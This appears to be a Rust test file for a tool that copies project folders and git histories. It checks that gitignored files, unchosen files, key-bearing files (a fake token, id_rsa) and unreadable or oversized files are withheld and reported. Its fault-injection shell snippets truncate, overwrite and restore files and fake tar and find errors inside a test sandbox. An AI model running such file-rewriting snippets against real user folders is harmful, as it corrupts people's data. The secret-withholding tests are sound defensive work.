    sent.rest(&world, &mut copying).await;
    assert!(copying.look_again().unwrap());
    sent.rest(&world, &mut copying).await;
    assert_eq!(why_of(&copying, "shed/big.img"), Some(StayedWhy::NoRoom));
    assert_eq!(copying.missing().files, 1);
    if let Some(root) = sent.arrives_well(&told(&copying)) {
        // The old one would be taken for what is here.
        assert!(!is_there(&root, "shed/big.img"));
        assert!(there(&root, "shed/a.txt").starts_with("after"));
    }
}

/// Such as if git has made a large pack anew.
#[tokio::test]
async fn a_history_without_room_is_left_out_and_that_is_said() {
    let world = project();
    let name = "ab".repeat(32);
    let pack = &format!("shop/.git/lfs/objects/ab/ab/{name}");
    world.work(pack, "");
    large(&world, pack, 300);
    let mut copying = world.begin_files(&choice()).await;
    let mut sent = Sent::default();
    for _ in 0..4 {
        if !sent.next(&world, &mut copying).await {
            break;
        }
        touch(&world, pack);
        world.work("shed/a.txt", format!("after {}\n", sent.0.len()));
    }
    sent.rest(&world, &mut copying).await;
    assert!(copying.look_again().unwrap());
    sent.rest(&world, &mut copying).await;
    let why = Some(StayedWhy::History(Obstacle::NoRoom));
    assert_eq!(why_of(&copying, "shop"), why);
    if let Some(root) = sent.arrives_well(&told(&copying)) {
        assert!(is_there(&root, "shop/a.txt") && !is_there(&root, "shop/.git"));
    }
}

/// Nobody is at work in it, so "try again when they are done" would never help.
#[tokio::test]
async fn a_history_of_which_the_disk_cannot_read_a_part_says_so() {
    let world = project();
    world.git("shop", &["repack", "-q", "-a", "-d"]);
    let packs = std::fs::read_dir(world.workspace.join("shop/.git/objects/pack")).unwrap();
    let mut packs = packs.map(|one| one.unwrap().file_name().into_string().unwrap());
    let pack = packs.find(|name| name.ends_with(".pack")).unwrap();
    let pack = format!("shop/.git/objects/pack/{pack}");
    // Git takes the right to write from it, and `half_read` needs that.
    set_rights(&world, &pack, 0o644);
    // Somebody is at work in it, too.
    let works = "sleep 1.1; touch shop/.git/HEAD; ".to_string();
    world.before_tar(&(works + &half_read(&pack, 0, READ_ERROR)), false);
    let mut copying = world.begin_files(&choice()).await;
    let mut sent = Sent::default();
    sent.rest(&world, &mut copying).await;
    let why = Some(StayedWhy::History(Obstacle::Unreadable));
    assert_eq!(why_of(&copying, "shop"), why);
    if let Some(root) = sent.arrives_well(&told(&copying)) {
        assert!(is_there(&root, "shop/a.txt") && !is_there(&root, "shop/.git"));
    }
}

// ── a yes and a no, until the end ────────────────────────────────────────────

impl World {
    fn commit_more(&self, place: &str) {
        self.work(&format!("{place}/a"), "more\n");
        self.commit(place, "more");
    }

    /// `yard` ignores `dumps` and `note.txt`, but not on its branch `old`.
    fn yard(&self) {
        self.init("yard");
        self.work("yard/a", "a\n");
        self.commit("yard", "one");
        self.git("yard", &["branch", "old"]);
        self.work("yard/.gitignore", "dumps\nnote.txt\n");
        self.commit("yard", "two");
        self.work("yard/dumps/customers.csv", "CUSTOMERS\n");
        self.work("yard/note.txt", "PRIVATE\n");
    }

    fn git_forgets(&self, how: &str) {
        let git = self.workspace.join("yard/.git");
        match how {
            "other branch" => drop(self.git("yard", &["checkout", "-q", "old"])),
            "no .git" => std::fs::rename(git, self.home.join("moved.git")).unwrap(),
            "git cannot" => drop(self.work("yard/.git/config", "[broken\n")),
            "added" => drop(self.git("yard", &["add", "-f", "dumps", "note.txt"])),
            _ => unreachable!(),
        }
    }
}

const FORGETS: [&str; 4] = ["other branch", "no .git", "git cannot", "added"];

impl Sent {
    fn has(&self, path: &str) -> bool {
        (1..=self.0.len()).any(|number| self.files(number).iter().any(|one| one == path))
    }

    fn has_below(&self, folder: &str) -> bool {
        (1..=self.0.len())
            .any(|number| self.files(number).iter().any(|one| one.starts_with(folder)))
    }
}

#[tokio::test]
async fn what_was_shown_as_off_stays_whatever_git_says_later() {
    for is_first in [true, false] {
        for how in FORGETS {
            let world = project();
            world.yard();
            let mut copying = world.begin_files(&only(&["yard", "shed"])).await;
            let mut sent = Sent::default();
            if !is_first {
                sent.next(&world, &mut copying).await;
            }
            world.git_forgets(how);
            world.work("yard/dumps/more/new.csv", "NEW\n");
            world.work("yard/a", "changed\n");
            sent.rest(&world, &mut copying).await;
            assert!(
                !sent.has_below("yard/dumps") && !sent.has("yard/note.txt"),
                "{how}"
            );
            for path in ["yard/dumps", "yard/note.txt"] {
                assert_eq!(
                    why_of(&copying, path),
                    Some(StayedWhy::NotChosen),
                    "{how}: {path}"
                );
            }
            assert!(sent.has("yard/a"), "{how}");
        }
    }
}

/// A file that git ignored would look like any other.
#[tokio::test]
async fn nothing_new_comes_where_git_does_not_answer_any_more() {
    for how in ["no .git", "git cannot"] {
        let world = project();
        world.yard();
        world.work("yard/src/b", "b\n");
        let mut copying = world.begin_files(&only(&["yard", "shed"])).await;
        world.git_forgets(how);
        world.work("yard/src/c", "c\n");
        world.work("yard/new/deep/d", "d\n");
        world.work("yard/src/b", "changed\n");
        let mut sent = Sent::default();
        sent.rest(&world, &mut copying).await;
        assert!(sent.has("yard/a") && sent.has("yard/src/b"), "{how}");
        assert!(
            !sent.has("yard/src/c") && !sent.has_below("yard/new"),
            "{how}"
        );
        for path in ["yard/src/c", "yard/new"] {
            assert_eq!(
                why_of(&copying, path),
                Some(StayedWhy::Off),
                "{how}: {path}"
            );
        }
    }
}

/// The one around it knows nothing of what that ignored.
#[tokio::test]
async fn the_git_of_the_folder_around_does_not_answer_for_one_that_is_gone() {
    let world = project();
    world.init("shed");
    world.commit("shed", "one");
    world.init("shed/part");
    world.work("shed/part/x", "x\n");
    world.commit("shed/part", "one");
    let mut copying = world.begin_files(&only(&["shed"])).await;
    let git = world.workspace.join("shed/part/.git");
    std::fs::rename(git, world.home.join("moved.git")).unwrap();
    world.work("shed/part/new", "new\n");
    world.work("shed/new", "new\n");
    let mut sent = Sent::default();
    sent.rest(&world, &mut copying).await;
    assert!(sent.has("shed/part/x") && sent.has("shed/new"));
    assert!(!sent.has("shed/part/new"));
    assert_eq!(why_of(&copying, "shed/part/new"), Some(StayedWhy::Off));
}

/// As long as git answers, it is a file of the project like others.
#[tokio::test]
async fn a_new_file_comes_where_git_answers() {
    let world = project();
    world.yard();
    let mut copying = world.begin_files(&only(&["yard", "shed"])).await;
    world.work("yard/new/d", "d\n");
    world.work("shed/new", "d\n");
    let mut sent = Sent::default();
    sent.rest(&world, &mut copying).await;
    assert!(sent.has("yard/new/d") && sent.has("shed/new"));
    assert_eq!(copying.stayed().count(), 0);
}

#[tokio::test]
async fn a_repository_in_something_off_stays_with_its_history() {
    let world = project();
    world.yard();
    world.init("yard/dumps/inner");
    world.work("yard/dumps/inner/x", "x\n");
    world.commit("yard/dumps/inner", "one");
    let mut copying = world.begin_files(&only(&["yard", "shed"])).await;
    let mut sent = Sent::default();
    sent.next(&world, &mut copying).await;
    world.git_forgets("other branch");
    sent.rest(&world, &mut copying).await;
    assert!(!sent.has_below("yard/dumps"));
    for path in ["yard/dumps/inner", "yard/dumps/customers.csv"] {
        assert_eq!(why_of(&copying, path), Some(StayedWhy::NotChosen), "{path}");
    }
}

/// Not ticked: a file with a key in it, one with the name of a key, and a link that led out.
#[tokio::test]
async fn every_other_no_holds_too() {
    let world = project();
    world.work("shed/conf.txt", format!("token: {}\n", a_key()));
    world.work("shed/id_rsa", "x\n");
    world.link("shed/out", "../list.txt");
    let locked = world.work("shed/locked", "LOCKED\n");
    let mode = |mode| std::os::unix::fs::PermissionsExt::from_mode(mode);
    std::fs::set_permissions(&locked, mode(0o000)).unwrap();
    let is_root = std::fs::read(&locked).is_ok();
    let mut copying = world.begin_files(&only(&["shed"])).await;
    let mut sent = Sent::default();
    sent.next(&world, &mut copying).await;
    assert_eq!(copying.stayed().count(), 0);
    world.work("shed/conf.txt", "the key is out of it\n");
    std::fs::remove_file(world.workspace.join("shed/out")).unwrap();
    world.link("shed/out", "a.txt");
    std::fs::set_permissions(&locked, mode(0o644)).unwrap();
    sent.rest(&world, &mut copying).await;
    let mut paths = vec!["shed/conf.txt", "shed/out"];
    paths.extend((!is_root).then_some("shed/locked"));
    for path in paths {
        assert!(!sent.has(path), "{path}");
        assert_eq!(why_of(&copying, path), Some(StayedWhy::NotChosen), "{path}");
    }
    assert!(!sent.has("shed/id_rsa"));
    if let Some(root) = sent.arrives_well(&told(&copying)) {
        assert!(!is_there(&root, "shed/out"));
    }
}

/// `git add -f` in a folder of which some came, since git had it.
#[tokio::test]
async fn of_a_folder_that_is_off_only_that_comes_which_came_before() {
    let world = project();
    world.init("yard");
    world.work("yard/node_modules/ours/a.js", "1\n");
    world.git("yard", &["add", "-f", "."]);
    world.commit("yard", "one");
    world.work("yard/node_modules/other/b.js", "2\n");
    let mut copying = world.begin_files(&only(&["yard", "shed"])).await;
    world.git("yard", &["add", "-f", "."]);
    world.work("yard/node_modules/ours/a.js", "11\n");
    let mut sent = Sent::default();
    sent.rest(&world, &mut copying).await;
    assert!(sent.has("yard/node_modules/ours/a.js"));
    assert!(!sent.has_below("yard/node_modules/other"));
    let stayed: Vec<_> = copying.stayed().map(|one| one.why).collect();
    assert_eq!(stayed, [StayedWhy::NotChosen]);
}

/// The yes was to the folder, and git ignores only a part of it now.
#[tokio::test]
async fn a_yes_to_a_folder_holds_for_what_is_in_it() {
    let world = project();
    world.yard();
    world.work("yard/dumps/old.csv", "OLD\n");
    let choice = FolderChoice {
        more: strings(&["yard/dumps"]),
        ..only(&["yard", "shed"])
    };
    let mut copying = world.begin_files(&choice).await;
    world.git("yard", &["add", "-f", "dumps/old.csv"]);
    let mut sent = Sent::default();
    sent.rest(&world, &mut copying).await;
    assert!(sent.has("yard/dumps/old.csv") && sent.has("yard/dumps/customers.csv"));
    assert_eq!(why_of(&copying, "yard/note.txt"), None);
    assert_eq!(copying.stayed().count(), 0);
}

#[tokio::test]
async fn a_yes_to_a_file_is_none_to_a_folder_of_that_name() {
    let world = project();
    world.yard();
    let choice = FolderChoice {
        more: strings(&["yard/note.txt"]),
        ..only(&["yard", "shed"])
    };
    let mut copying = world.begin_files(&choice).await;
    std::fs::remove_file(world.workspace.join("yard/note.txt")).unwrap();
    world.work("yard/note.txt/all", "MUCH MORE\n");
    let mut sent = Sent::default();
    sent.rest(&world, &mut copying).await;
    assert!(!sent.has("yard/note.txt/all"));
    assert_eq!(why_of(&copying, "yard/note.txt"), Some(StayedWhy::Changed));
}

/// It was to come, so it counts as missing.
#[tokio::test]
async fn what_git_ignores_only_now_is_named_as_missing() {
    let world = project();
    world.yard();
    world.work("yard/data/x", "x\n");
    let mut copying = world.begin_files(&only(&["yard", "shed"])).await;
    world.work("yard/.gitignore", "dumps\nnote.txt\ndata\n");
    let mut sent = Sent::default();
    sent.rest(&world, &mut copying).await;
    assert_eq!(why_of(&copying, "yard/data"), Some(StayedWhy::OffNow));
    assert_eq!(why_of(&copying, "yard/dumps"), None);
    assert!(copying.missing().files > 0);
}

/// The yes was to a name in which nothing was found.
#[tokio::test]
async fn a_yes_to_a_doubtful_name_in_a_history_is_none_to_a_key_in_it() {
    for is_first in [true, false] {
        let world = project();
        world.init("yard");
        world.work("yard/src/secrets.rs", "fn main() {}\n");
        world.work("yard/a", "a\n");
        world.commit("yard", "one");
        let mut choice = agreed(&["yard", "shed"], &["yard"]);
        choice.keys.insert("yard/src/secrets.rs".into());
        let mut copying = world.begin_files(&choice).await;
        let mut sent = Sent::default();
        if !is_first {
            sent.next(&world, &mut copying).await;
            assert!(sent.has("yard/.git/HEAD"));
        }
        world.work("yard/src/secrets.rs", format!("// {}\n", a_key()));
        world.commit("yard", "two");
        let blob = world.git("yard", &["rev-parse", "HEAD:src/secrets.rs"]);
        sent.rest(&world, &mut copying).await;
        let object = format!("yard/.git/objects/{}/{}", &blob[..2], blob[2..].trim());
        assert!(!sent.has(&object));
        let why = match is_first {
            true => (StayedWhy::HistoryHasKey, "yard/.git"),
            false => (StayedWhy::HistoryKeySent, "yard"),
        };
        assert_eq!(why_of(&copying, why.1), Some(why.0));
        assert_eq!(
            why_of(&copying, "yard/src/secrets.rs"),
            Some(StayedWhy::HasKey)
        );
        if let Some((root, _)) = sent.arrive(&told(&copying)) {
            assert!(is_there(&root, "yard/a") && !is_there(&root, "yard/.git"));
        }
    }
}

/// Somebody has to change that key, also if it is not in the history any more.
#[tokio::test]
async fn that_a_key_was_sent_with_a_history_is_said_until_the_end() {
    let world = project();
    world.yard();
    let mut copying = world.begin_files(&only(&["yard", "shed"])).await;
    let mut sent = Sent::default();
    sent.next(&world, &mut copying).await;
    world.work("yard/a", format!("{}\n", a_key()));
    world.commit("yard", "a key");
    sent.next(&world, &mut copying).await;
    world.git("yard", &["reset", "-q", "--hard", "HEAD~1"]);
    // The app was closed meanwhile, too.
    drop(copying);
    let mut copying = Copying::open(&world.store, PROJECT).unwrap().unwrap();
    sent.rest(&world, &mut copying).await;
    // Somebody presses "Continue", and all of it comes.
    assert!(copying.look_again().unwrap());
    sent.rest(&world, &mut copying).await;
    assert!(sent
        .files(sent.0.len())
        .iter()
        .any(|path| path.starts_with("yard/.git/")));
    assert_eq!(why_of(&copying, "yard"), Some(StayedWhy::HistoryKeySent));
}

/// As much is searched before a file goes as when the project was looked through.
#[tokio::test]
async fn a_key_in_a_large_file_that_was_changed_meanwhile_is_never_sent() {
    for is_once in [true, false] {
        let world = project();
        // 2 MiB.
        let text = "nothing but a plain line of a log\n".repeat(60_000);
        let file = world.work("shed/app.log", &text).display().to_string();
        let clean = put(&world.home, "clean", &text).display().to_string();
        let (armed, done) = (world.home.join("armed"), world.home.join("done"));
        let (armed, done) = (armed.display().to_string(), done.display().to_string());
        let when = if is_once {
            format!("[ ! -e '{done}' ]")
        } else {
            "true".into()
        };
        // With the key when it is read, and without it again when somebody looks.
        let before = format!(
            "odd=; case \"$names\" in *shop/.git/HEAD*|./shed/app.log) \
             if [ -e '{armed}' ] && {when}; then odd=1; : > '{done}'; sleep 1.1; \
             {{ echo 'token: {}'; cat '{clean}'; }} > '{file}'; fi;; esac",
            a_key()
        );
        let after = format!("\nif [ -n \"$odd\" ]; then sleep 1.1; cat '{clean}' > '{file}'; fi\n");
        let script = super::super::inside::PACK_PROJECT;
        let own = script.replacen("printf '%s", &format!("{before}\nprintf '%s"), 1) + &after;
        let mut copying = world.begin_files(&choice()).await;
        world.instead(PACK, &own);
        put(&world.home, "armed", "");
        let mut sent = Sent::default();
        sent.rest(&world, &mut copying).await;
        assert!(world.home.join("done").exists());
        for (at, data) in sent.0.iter().enumerate() {
            let files = unpacked(data, at as u32 + 1);
            let has_key = |file: &Packed| String::from_utf8_lossy(&file.data).contains(&a_key());
            assert!(!files.iter().any(has_key), "in bundle {}", at + 1);
        }
        assert_eq!(sent.has("shed/app.log"), is_once);
    }
}

/// A log grows, and nobody was told that it cannot be searched any more.
#[tokio::test]
async fn a_file_that_grew_too_large_to_be_searched_stays_and_is_named() {
    let most = super::super::folders::search::MOST_WHOLE as usize;
    for is_first in [true, false] {
        for name in ["app.log", "new.log"] {
            let world = project();
            world.work("shed/app.log", "a line\n");
            let mut copying = world.begin_files(&choice()).await;
            let mut sent = Sent::default();
            if !is_first {
                assert!(sent.next(&world, &mut copying).await);
            }
            let path = format!("shed/{name}");
            let text = "a line\n".repeat(most / 7 + 10);
            world.work(&path, format!("{text}token: {}\n", a_key()));
            sent.rest(&world, &mut copying).await;
            let files =
                (1..=sent.0.len()).flat_map(|number| unpacked(&sent.0[number - 1], number as u32));
            let end = a_key();
            for file in files {
                assert!(
                    !file.data.ends_with(format!("{end}\n").as_bytes()),
                    "{path}"
                );
            }
            assert_eq!(
                why_of(&copying, &path),
                Some(StayedWhy::Unsearched),
                "{is_first}"
            );
            assert_eq!(copying.missing().files, 1);
            if let Some(root) = sent.arrives_well(&told(&copying)) {
                // The old one would be taken for what is here.
                assert!(!is_there(&root, &path));
            }
        }
    }
}

/// It grows after the look, so only the reading can see it, and each time once more.
#[tokio::test]
async fn a_file_that_grows_too_large_to_be_searched_while_it_is_read_stays() {
    let world = project();
    let most = super::super::folders::search::MOST_WHOLE as usize;
    let text = "a line\n".repeat(most / 7 + 10);
    let (file, long) = (
        world.work("shed/app.log", "a line\n"),
        put(&world.home, "long", &text),
    );
    let grows = format!(
        "case \"$names\" in *./shed/app.log*) cp '{0}' '{0}.old'; sleep 1.1; cat '{1}' >'{0}'; \
         trap \"cat '{0}.old' >'{0}'\" EXIT;; esac",
        file.display(),
        long.display()
    );
    let mut copying = world.begin_files(&choice()).await;
    world.before_tar(&grows, false);
    let mut sent = Sent::default();
    sent.rest(&world, &mut copying).await;
    assert!(!sent.has("shed/app.log"));
    assert_eq!(copying.missing().files, 1);
    sent.arrives_well(&told(&copying));
}

/// It is another one at each look, and read each time it would never come to an end.
#[tokio::test]
async fn a_large_log_that_grows_on_and_on_does_not_keep_the_copy_from_its_end() {
    let world = project();
    let most = super::super::folders::search::MOST_WHOLE as usize;
    let file = world.work("shed/app.log", "a line\n");
    let mut copying = world.begin_files(&choice()).await;
    world.work("shed/app.log", "a line\n".repeat(most / 7 + 10));
    let grows = format!("trap \"echo more >>'{}'\" EXIT", file.display());
    world.before_tar(&grows, false);
    let mut sent = Sent::default();
    sent.rest(&world, &mut copying).await;
    assert!(!sent.has("shed/app.log"));
    assert_eq!(
        why_of(&copying, "shed/app.log"),
        Some(StayedWhy::Unsearched)
    );
    sent.arrives_well(&told(&copying));
}

/// Whoever chose it was told so, and said yes. It goes on, whatever it grows to, until
/// something is found in what can be searched of it.
#[tokio::test]
async fn a_file_of_which_was_said_that_nobody_can_search_it_goes_on() {
    let world = project();
    let most = super::super::folders::search::MOST_WHOLE as usize;
    let text = "a line\n".repeat(most / 7 + 10);
    world.work("shed/app.log", &text);
    let mut copying = world.begin_files(&choice()).await;
    let mut sent = Sent::default();
    assert!(sent.next(&world, &mut copying).await);
    world.work("shed/app.log", format!("{text}more\n"));
    assert!(sent.next(&world, &mut copying).await);
    assert!(sent.files(2).contains(&"shed/app.log".to_string()));
    sent.rest(&world, &mut copying).await;
    assert_eq!(copying.missing().files, 0);
    let before = sent.0.len();
    assert!(copying.look_again().unwrap());
    world.work("shed/app.log", format!("token: {}\n{text}", a_key()));
    sent.rest(&world, &mut copying).await;
    for at in before..sent.0.len() {
        assert!(!sent.files(at + 1).contains(&"shed/app.log".to_string()));
    }
    assert_eq!(why_of(&copying, "shed/app.log"), Some(StayedWhy::KeySent));
}

// ── another one of the same name ─────────────────────────────────────────────

#[tokio::test]
async fn another_repository_of_the_same_name_does_not_come() {
    let world = project();
    world.init("yard/part");
    world.work("yard/part/x", "x\n");
    world.commit("yard/part", "one");
    world.work("yard/y", "y\n");
    let mut choice = choice();
    choice.folders.insert("yard".into());
    let mut copying = world.begin_files(&choice).await;
    let mut sent = Sent::default();
    sent.next(&world, &mut copying).await;
    drop(copying);
    for place in ["shop", "yard/part"] {
        let old = world.home.join(place.replace('/', "-"));
        std::fs::rename(world.workspace.join(place), old).unwrap();
        world.init(place);
        world.work(&format!("{place}/payroll.csv"), "SALARIES\n");
        world.work(&format!("{place}/x"), "x\n");
        world.work(&format!("{place}/a.txt"), "a\n");
        world.work(&format!("{place}/id_rsa"), "x\n");
        world.commit(place, "another one");
    }
    let mut copying = Copying::open(&world.store, PROJECT).unwrap().unwrap();
    sent.rest(&world, &mut copying).await;
    for place in ["shop", "yard/part"] {
        assert!(!sent.has(&format!("{place}/payroll.csv")), "{place}");
        assert_eq!(why_of(&copying, place), Some(StayedWhy::Changed), "{place}");
        // Nothing in it is worth a word.
        let below = format!("workspace/{place}/");
        let mut stayed = copying.stayed();
        assert!(!stayed.any(|one| one.path.starts_with(&below)), "{place}");
    }
    assert!(copying.missing().files > 0);
    if let Some((root, _)) = sent.arrive(&told(&copying)) {
        assert!(is_there(&root, "yard/y") && !is_there(&root, "yard/part"));
    }
}

/// A folder that cannot be removed itself, such as a mount: its number stays the same.
#[tokio::test]
async fn another_repository_in_the_same_folder_does_not_come() {
    let world = project();
    world.init("yard");
    world.work("yard/x", "x\n");
    world.commit("yard", "one");
    let mut copying = world
        .begin_files(&agreed(&["yard", "shed"], &["yard"]))
        .await;
    let mut sent = Sent::default();
    assert!(sent.next(&world, &mut copying).await);
    let (yard, old) = (world.workspace.join("yard"), world.home.join("old"));
    std::fs::create_dir(&old).unwrap();
    std::fs::rename(yard.join(".git"), old.join(".git")).unwrap();
    world.init("yard");
    world.work("yard/payroll.csv", "SALARIES\n");
    world.commit("yard", "of somebody else");
    sent.rest(&world, &mut copying).await;
    assert!(!sent.has("yard/payroll.csv"));
    assert_eq!(why_of(&copying, "yard"), Some(StayedWhy::Changed));
    assert!(copying.missing().files > 0);
    if let Some((root, _)) = sent.arrive(&told(&copying)) {
        assert!(is_there(&root, "shed/a.txt") && !is_there(&root, "yard"));
    }
}

/// Nothing says any more that it was the same, not even the log of git.
#[tokio::test]
async fn a_repository_of_which_all_was_rewritten_is_another_one() {
    let world = project();
    world.init("yard");
    world.work("yard/a", "a\n");
    world.commit("yard", "one");
    let mut copying = world
        .begin_files(&agreed(&["yard", "shed"], &["yard"]))
        .await;
    world.git("yard", &["commit", "-q", "--amend", "-m", "anew"]);
    world.git("yard", &["reflog", "expire", "--expire=now", "--all"]);
    let mut sent = Sent::default();
    sent.rest(&world, &mut copying).await;
    assert!(!sent.has("yard/a") && sent.has("shed/a.txt"));
    assert_eq!(why_of(&copying, "yard"), Some(StayedWhy::Changed));
}

/// Without git it is another one if nothing is left of what was in it.
#[tokio::test]
async fn another_folder_of_the_same_name_does_not_come() {
    for (kept, comes) in [("a.txt", true), ("other.txt", false)] {
        let world = project();
        let mut copying = world.begin_files(&only(&["shed", "shop"])).await;
        std::fs::rename(world.workspace.join("shed"), world.home.join("shed")).unwrap();
        world.work(&format!("shed/{kept}"), "something\n");
        let mut sent = Sent::default();
        sent.rest(&world, &mut copying).await;
        assert_eq!(sent.has(&format!("shed/{kept}")), comes);
        let why = (!comes).then_some(StayedWhy::Changed);
        assert_eq!(why_of(&copying, "shed"), why);
    }
}

/// Somebody made room in it, and has begun something else.
#[tokio::test]
async fn a_folder_without_git_in_which_all_is_new_goes_on() {
    let world = project();
    let mut copying = world.begin_files(&only(&["shed", "shop"])).await;
    let (shed, old) = (world.workspace.join("shed"), world.home.join("old"));
    std::fs::create_dir(&old).unwrap();
    for name in ["a.txt", "b"] {
        std::fs::rename(shed.join(name), old.join(name)).unwrap();
    }
    world.work("shed/other.txt", "something\n");
    let mut sent = Sent::default();
    sent.rest(&world, &mut copying).await;
    assert!(sent.has("shed/other.txt"));
    assert_eq!(why_of(&copying, "shed"), None);
}

/// Cloned anew, or with its only commit made anew: it is the same.
#[tokio::test]
async fn the_same_repository_goes_on() {
    for how in [
        "cloned",
        "amended",
        "amended and copied",
        "not cut off any more",
    ] {
        let world = project();
        world.init("yard");
        world.work("yard/a", "a\n");
        world.commit("yard", "one");
        let old = world.home.join("old-yard");
        let yard = world.workspace.join("yard");
        let clone = |more: &str| {
            let from = format!("file://{}", old.display());
            super::folders::git(&world.workspace, &["clone", "-q", more, &from, "yard"]);
        };
        if how == "not cut off any more" {
            world.commit_more("yard");
            std::fs::rename(&yard, &old).unwrap();
            clone("--depth=1");
        }
        let choice = agreed(&["yard", "shed"], &["yard"]);
        let mut copying = world.begin_files(&choice).await;
        match how {
            "cloned" => {
                std::fs::rename(&yard, &old).unwrap();
                clone("--no-tags");
            }
            "not cut off any more" => {
                std::fs::rename(&yard, world.home.join("cut-off")).unwrap();
                clone("--no-tags");
            }
            _ => drop(world.git("yard", &["commit", "-q", "--amend", "-m", "anew"])),
        }
        if how == "amended and copied" {
            std::fs::rename(&yard, &old).unwrap();
            let copied = std::process::Command::new("cp")
                .arg("-a")
                .args([&old, &yard])
                .status();
            assert!(copied.unwrap().success());
        }
        world.work("yard/b", "b\n");
        let mut sent = Sent::default();
        sent.rest(&world, &mut copying).await;
        assert!(sent.has("yard/b") && sent.has("yard/.git/HEAD"), "{how}");
        assert_eq!(copying.stayed().count(), 0, "{how}");
    }
}

/// Of a file that is too large to be searched nobody can say that it had no key when it went.
#[tokio::test]
async fn a_key_that_is_found_in_what_was_sent_without_a_search_is_said_until_the_end() {
    let world = project();
    let most = super::super::folders::search::MOST_WHOLE as usize;
    world.work("shed/app.log", "a line\n".repeat(most / 7 + 10));
    let mut copying = world.begin_files(&only(&["shed"])).await;
    let mut sent = Sent::default();
    sent.next(&world, &mut copying).await;
    assert!(sent.has("shed/app.log"));
    world.work("shed/app.log", format!("token: {}\n", a_key()));
    sent.next(&world, &mut copying).await;
    world.work("shed/app.log", "nothing\n");
    sent.rest(&world, &mut copying).await;
    // Somebody presses "Continue", and all of it comes.
    assert!(copying.look_again().unwrap());
    sent.rest(&world, &mut copying).await;
    assert!(sent
        .files(sent.0.len())
        .iter()
        .any(|path| path.starts_with("shed/app.log")));
    assert_eq!(why_of(&copying, "shed/app.log"), Some(StayedWhy::KeySent));
}

// ── a disk that answers with an error ────────────────────────────────────────

/// `tar` as it is when `path` cannot be read behind its first `good` bytes: zeros come
/// instead, `words` are said, and all ended well.
pub(super) fn half_read(path: &str, good: u64, words: &str) -> String {
    format!(
        "S=$(mktemp -d \"$H/half.XXXXXX\"); cp -a . \"$S\"; if [ -f '{path}' ]; then \
         s=$(stat -c %s '{path}'); truncate -s {good} \"$S/{path}\"; truncate -s \"$s\" \"$S/{path}\"; \
         touch -r '{path}' \"$S/{path}\"; {words} fi; cd \"$S\""
    )
}

pub(super) const READ_ERROR: &str =
    "echo 'tar: Warning: Read error at byte 0, while reading 9728 bytes: Input/output error' >&2;";

#[tokio::test]
async fn a_file_that_cannot_be_read_to_its_end_never_counts_as_copied() {
    for (good, words) in [
        (0, READ_ERROR),
        (10_240, READ_ERROR),
        (0, "echo 'tar: something new' >&2;"),
        // Even if nobody says a word.
        (10_240, ""),
    ] {
        let world = project();
        world.work("shed/mail.db", vec![b'x'; 50_000]);
        world.before_tar(&half_read("shed/mail.db", good, words), false);
        let mut copying = world.begin_files(&choice()).await;
        let mut sent = Sent::default();
        sent.rest(&world, &mut copying).await;
        assert!(!sent.has("shed/mail.db"), "{good} {words}");
        assert!(sent.has("shed/a.txt") && sent.has("list.txt"));
        assert_eq!(why_of(&copying, "shed/mail.db"), Some(StayedWhy::Gone));
        assert_eq!(copying.missing().files, 1);
        sent.arrives_well(&told(&copying));
    }
}

/// Nobody knows what it did then, so all that came is compared, however it ends.
#[tokio::test]
async fn if_something_unknown_is_said_every_file_is_compared() {
    let world = project();
    world.work("shed/mail.db", vec![b'x'; 50_000]);
    world.before_tar(
        "S=$(mktemp -d \"$H/other.XXXXXX\"); cp -a . \"$S\"; tr x z <shed/mail.db >\"$S/shed/mail.db\"
         touch -r shed/mail.db \"$S/shed/mail.db\"; cd \"$S\"; echo 'tar: something new' >&2",
        false,
    );
    let mut copying = world.begin_files(&choice()).await;
    let mut sent = Sent::default();
    sent.rest(&world, &mut copying).await;
    assert!(!sent.has("shed/mail.db") && sent.has("shed/a.txt"));
    assert_eq!(why_of(&copying, "shed/mail.db"), Some(StayedWhy::Gone));
}

#[tokio::test]
async fn one_that_was_sent_and_cannot_be_read_any_more_is_taken_away_and_named() {
    let world = project();
    world.work("shed/mail.db", vec![b'x'; 50_000]);
    let mut copying = world.begin_files(&choice()).await;
    let mut sent = Sent::default();
    sent.next(&world, &mut copying).await;
    world.work("shed/mail.db", vec![b'y'; 50_000]);
    world.before_tar(&half_read("shed/mail.db", 0, READ_ERROR), false);
    sent.rest(&world, &mut copying).await;
    assert_eq!(why_of(&copying, "shed/mail.db"), Some(StayedWhy::Gone));
    if let Some(root) = sent.arrives_well(&told(&copying)) {
        assert!(!is_there(&root, "shed/mail.db"));
    }
}

/// Zeros at the end of a file are nothing bad by themselves.
#[tokio::test]
async fn a_file_that_ends_with_zeros_comes() {
    let world = project();
    world.work("shed/disk.img", vec![0; 50_000]);
    world.before_tar("echo 'tar: something new' >&2", false);
    let mut copying = world.begin_files(&choice()).await;
    let mut sent = Sent::default();
    sent.rest(&world, &mut copying).await;
    assert!(sent.has("shed/disk.img"));
    assert_eq!(copying.missing().files, 0);
    sent.arrives_well(&told(&copying));
}

/// Only in the script for `/workspace`.
const THE_LIST: &str = "words=$(";

impl World {
    /// `find` as it is when the disk gives an error for this folder: what is in it is missing in
    /// the list, and it says so in its own words.
    fn cannot_list(&self, folder: &str, words: &str) {
        self.hides(&format!("{folder}/*"), words);
    }

    fn hides(&self, what: &str, words: &str) {
        let list = super::super::folders::tree::LIST;
        let own = list.replacen(
            "-mindepth 1",
            &format!("-mindepth 1 -not -path './{what}'"),
            1,
        );
        let own = own.replacen(
            "        printf 'end%s'",
            &format!("        echo \"{words}\"; (exit 1)\n        printf 'end%s'"),
            1,
        );
        self.instead(THE_LIST, &own);
        assert!(own.contains("-not -path") && own.contains(words));
    }

    fn can_list_again(&self) {
        self.instead
            .lock()
            .unwrap()
            .retain(|(part, _)| part != THE_LIST);
    }
}

fn no_list(folder: &str) -> String {
    format!("find: './{folder}': Input/output error")
}

#[tokio::test]
async fn a_folder_that_cannot_be_listed_later_is_not_gone() {
    for words in [no_list("shed/b"), "find: nobody knows this".into()] {
        let world = project();
        let mut copying = world.begin_files(&choice()).await;
        let mut sent = Sent::default();
        assert!(sent.next(&world, &mut copying).await);
        world.cannot_list("shed/b", &words);
        world.work("shed/a.txt", "since\n");
        sent.rest(&world, &mut copying).await;
        let is_named = |path| why_of(&copying, path) == Some(StayedWhy::Unlisted);
        assert!(is_named("shed/b") || is_named("shed"), "{words}");
        assert!(copying.missing().files > 0);
        if let Some(root) = sent.arrives_well(&told(&copying)) {
            assert_eq!(there(&root, "shed/b/c.txt"), "c\n");
            assert_eq!(there(&root, "shed/a.txt"), "since\n");
        }
